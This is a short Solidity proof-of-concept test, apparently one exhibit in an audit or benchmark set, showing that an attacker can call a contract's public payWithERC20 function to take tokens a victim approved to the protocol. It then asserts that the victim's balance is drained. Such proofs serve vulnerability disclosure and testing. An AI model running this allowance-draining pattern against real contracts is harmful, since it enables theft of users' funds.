// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_406_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 amount = 100e18;

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Victim holds tokens and approves the protocol as normal setup.
        mockToken.mint(victim, amount);
        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        // Attacker directly consumes the victim's allowance via the public payWithERC20.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not steal approved tokens");
        assertEq(mockToken.balanceOf(victim), 0, "victim balance not drained");
    }
}
